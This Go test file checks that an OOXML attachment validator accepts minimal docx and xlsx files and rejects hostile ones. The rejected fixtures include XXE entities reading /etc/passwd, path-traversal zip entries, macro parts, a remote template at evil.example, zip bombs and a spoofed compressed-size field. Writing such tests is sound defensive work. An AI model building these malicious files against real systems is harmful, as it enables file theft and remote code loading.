package attachments

import (
	"archive/zip"
	"bytes"
	"encoding/binary"
	"strings"
	"testing"
)

func buildZip(t *testing.T, entries map[string]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, body := range entries {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatalf("create zip entry %q: %v", name, err)
		}
		if _, err := w.Write([]byte(body)); err != nil {
			t.Fatalf("write zip entry %q: %v", name, err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatalf("close zip: %v", err)
	}
	return buf.Bytes()
}

func minimalDocx(t *testing.T) []byte {
	t.Helper()
	return buildZip(t, map[string]string{
		"[Content_Types].xml": `<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/></Types>`,
		"_rels/.rels":         `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>`,
		"word/document.xml":   `<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Hello</w:t></w:r></w:p></w:body></w:document>`,
	})
}

func minimalXlsx(t *testing.T) []byte {
	t.Helper()
	return buildZip(t, map[string]string{
		"[Content_Types].xml": `<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/></Types>`,
		"_rels/.rels":         `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>`,
		"xl/workbook.xml":     `<?xml version="1.0" encoding="UTF-8"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"/>`,
	})
}

func TestIsOOXML(t *testing.T) {
	if !IsOOXML(typeDocx) || !IsOOXML(typeXlsx) {
		t.Fatal("expected docx and xlsx to be OOXML")
	}
	for _, ct := range []string{"image/png", "application/pdf", "application/zip", ""} {
		if IsOOXML(ct) {
			t.Errorf("IsOOXML(%q) = true, want false", ct)
		}
	}
}

func TestValidateOOXMLValid(t *testing.T) {
	if !ValidateOOXML(typeDocx, minimalDocx(t)) {
		t.Error("valid minimal docx rejected")
	}
	if !ValidateOOXML(typeXlsx, minimalXlsx(t)) {
		t.Error("valid minimal xlsx rejected")
	}
	// External https:// hyperlink in .rels is allowed.
	docxWithHyperlink := buildZip(t, map[string]string{
		"[Content_Types].xml":          `<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/></Types>`,
		"_rels/.rels":                  `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>`,
		"word/document.xml":            `<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"/>`,
		"word/_rels/document.xml.rels": `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.com/docs" TargetMode="External"/></Relationships>`,
	})
	if !ValidateOOXML(typeDocx, docxWithHyperlink) {
		t.Error("valid docx with external https hyperlink rejected")
	}
}

func TestValidateOOXMLRejects(t *testing.T) {
	tests := map[string]struct {
		ctype string
		data  []byte
	}{
		"not a zip": {
			typeDocx,
			[]byte("not a zip file at all"),
		},
		"arbitrary zip missing OOXML parts": {
			typeDocx,
			buildZip(t, map[string]string{"readme.txt": "hello"}),
		},
		"missing content types": {
			typeDocx,
			buildZip(t, map[string]string{"word/document.xml": "<w:document/>"}),
		},
		"docx disguised as xlsx": {
			typeXlsx,
			minimalDocx(t),
		},
		"xlsx disguised as docx": {
			typeDocx,
			minimalXlsx(t),
		},
		"vbaProject macro binary": {
			typeXlsx,
			buildZip(t, map[string]string{
				"[Content_Types].xml": `<Types/>`,
				"xl/workbook.xml":     `<workbook/>`,
				"xl/vbaProject.bin":   "macro bytes",
			}),
		},
		"bin inside word": {
			typeDocx,
			buildZip(t, map[string]string{
				"[Content_Types].xml": `<Types/>`,
				"word/document.xml":   `<w:document/>`,
				"word/printer.bin":    "binary",
			}),
		},
		"activeX path": {
			typeDocx,
			buildZip(t, map[string]string{
				"[Content_Types].xml":       `<Types/>`,
				"word/document.xml":         `<w:document/>`,
				"word/activeX/activeX1.xml": `<ax/>`,
			}),
		},
		"embeddings path": {
			typeDocx,
			buildZip(t, map[string]string{
				"[Content_Types].xml":            `<Types/>`,
				"word/document.xml":              `<w:document/>`,
				"word/embeddings/oleObject1.xml": `<ole/>`,
			}),
		},
		"macroEnabled in Content_Types": {
			typeXlsx,
			buildZip(t, map[string]string{
				"[Content_Types].xml": `<Types><Override PartName="/xl/workbook.xml" ContentType="application/vnd.ms-excel.sheet.macroEnabled.main+xml"/></Types>`,
				"xl/workbook.xml":     `<workbook/>`,
			}),
		},
		"vbaProject in rels": {
			typeDocx,
			buildZip(t, map[string]string{
				"[Content_Types].xml": `<Types/>`,
				"word/document.xml":   `<w:document/>`,
				"_rels/.rels":         `<Relationships><Relationship Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vba.xml"/></Relationships>`,
			}),
		},
		"XXE DOCTYPE in document": {
			typeDocx,
			buildZip(t, map[string]string{
				"[Content_Types].xml": `<Types/>`,
				"word/document.xml":   `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><w:document>&xxe;</w:document>`,
			}),
		},
		"XXE DOCTYPE in rels": {
			typeXlsx,
			buildZip(t, map[string]string{
				"[Content_Types].xml": `<Types/>`,
				"xl/workbook.xml":     `<workbook/>`,
				"_rels/.rels":         `<!DOCTYPE rels><Relationships/>`,
			}),
		},
		"path traversal entry": {
			typeDocx,
			buildZip(t, map[string]string{
				"[Content_Types].xml": `<Types/>`,
				"word/document.xml":   `<w:document/>`,
				"../evil.txt":         "pwn",
			}),
		},
		"leading slash entry": {
			typeDocx,
			buildZip(t, map[string]string{
				"[Content_Types].xml": `<Types/>`,
				"word/document.xml":   `<w:document/>`,
				"/etc/passwd":         "root",
			}),
		},
		"backslash entry": {
			typeDocx,
			buildZip(t, map[string]string{
				"[Content_Types].xml": `<Types/>`,
				"word/document.xml":   `<w:document/>`,
				`word\evil.xml`:       `<x/>`,
			}),
		},
		"high compression ratio zip bomb": {
			typeDocx,
			buildZip(t, map[string]string{
				"[Content_Types].xml": `<Types/>`,
				"word/document.xml":   `<w:document>` + strings.Repeat("A", 2<<20) + `</w:document>`,
			}),
		},
		"numeric char-ref bypass in Content_Types": {
			typeXlsx,
			buildZip(t, map[string]string{
				"[Content_Types].xml": `<Types><Override PartName="/xl/workbook.xml" ContentType="application/vnd.ms-excel.sheet.&#109;acroEnabled.main+xml"/></Types>`,
				"xl/workbook.xml":     `<workbook/>`,
			}),
		},
		"non-UTF-8 XML encoding IBM037": {
			typeDocx,
			buildZip(t, map[string]string{
				"[Content_Types].xml": `<?xml version="1.0" encoding="IBM037"?><Types/>`,
				"word/document.xml":   `<w:document/>`,
			}),
		},
		"external attachedTemplate in rels": {
			typeDocx,
			buildZip(t, map[string]string{
				"[Content_Types].xml":          `<Types/>`,
				"word/document.xml":            `<w:document/>`,
				"word/_rels/settings.xml.rels": `<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/payload.dotm" TargetMode="External"/></Relationships>`,
			}),
		},
		"external hyperlink with file scheme in rels": {
			typeDocx,
			buildZip(t, map[string]string{
				"[Content_Types].xml":          `<Types/>`,
				"word/document.xml":            `<w:document/>`,
				"word/_rels/document.xml.rels": `<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="file://evil.example/share/x" TargetMode="External"/></Relationships>`,
			}),
		},
		"excel 4.0 macrosheet content type at worksheet path": {
			typeXlsx,
			buildZip(t, map[string]string{
				"[Content_Types].xml":      `<Types><Override PartName="/xl/worksheets/sheet2.xml" ContentType="application/vnd.ms-excel.macrosheet+xml"/></Types>`,
				"xl/workbook.xml":          `<workbook/>`,
				"xl/worksheets/sheet2.xml": `<xm:macrosheet xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main"/>`,
			}),
		},
		"bin at arbitrary custom path": {
			typeDocx,
			buildZip(t, map[string]string{
				"[Content_Types].xml": `<Types/>`,
				"word/document.xml":   `<w:document/>`,
				"custom/payload.bin":  "binary payload",
			}),
		},
		"vml containing DOCTYPE": {
			typeDocx,
			buildZip(t, map[string]string{
				"[Content_Types].xml":        `<Types><Default Extension="vml" ContentType="application/vnd.openxmlformats-officedocument.vmlDrawing"/></Types>`,
				"word/document.xml":          `<w:document/>`,
				"word/drawings/drawing1.vml": `<!DOCTYPE vml [<!ENTITY x SYSTEM "file:///etc/passwd">]><xml/>`,
			}),
		},
		"custom XML extension declared in Content_Types containing DOCTYPE": {
			typeDocx,
			buildZip(t, map[string]string{
				"[Content_Types].xml": `<Types><Default Extension="foo" ContentType="application/xml"/></Types>`,
				"word/document.xml":   `<w:document/>`,
				"word/custom.foo":     `<!DOCTYPE foo><root/>`,
			}),
		},
		"spoofed CompressedSize64 in central directory": {
			typeDocx,
			spoofCompressedSize(t, buildZip(t, map[string]string{
				"[Content_Types].xml": `<Types/>`,
				"word/document.xml":   `<w:document>` + strings.Repeat("A", 2<<20) + `</w:document>`,
			}), "word/document.xml", 1<<20),
		},
	}

	for name, tc := range tests {
		t.Run(name, func(t *testing.T) {
			if ValidateOOXML(tc.ctype, tc.data) {
				t.Errorf("%s: ValidateOOXML returned true, want false", name)
			}
		})
	}
}

// spoofCompressedSize patches the central directory CompressedSize field of
// targetName to fakeSize so naive ratio checks using only header fields would
// be fooled.
func spoofCompressedSize(t *testing.T, zipData []byte, targetName string, fakeSize uint32) []byte {
	t.Helper()
	out := append([]byte(nil), zipData...)
	// Central directory file header signature is PK\x01\x02 (0x02014b50).
	sig := []byte{0x50, 0x4b, 0x01, 0x02}
	off := 0
	for {
		idx := bytes.Index(out[off:], sig)
		if idx < 0 {
			t.Fatalf("central directory entry %q not found", targetName)
		}
		pos := off + idx
		if pos+46 > len(out) {
			t.Fatalf("truncated central directory header at %d", pos)
		}
		nameLen := int(binary.LittleEndian.Uint16(out[pos+28 : pos+30]))
		if pos+46+nameLen <= len(out) && string(out[pos+46:pos+46+nameLen]) == targetName {
			binary.LittleEndian.PutUint32(out[pos+20:pos+24], fakeSize)
			return out
		}
		off = pos + 4
	}
}
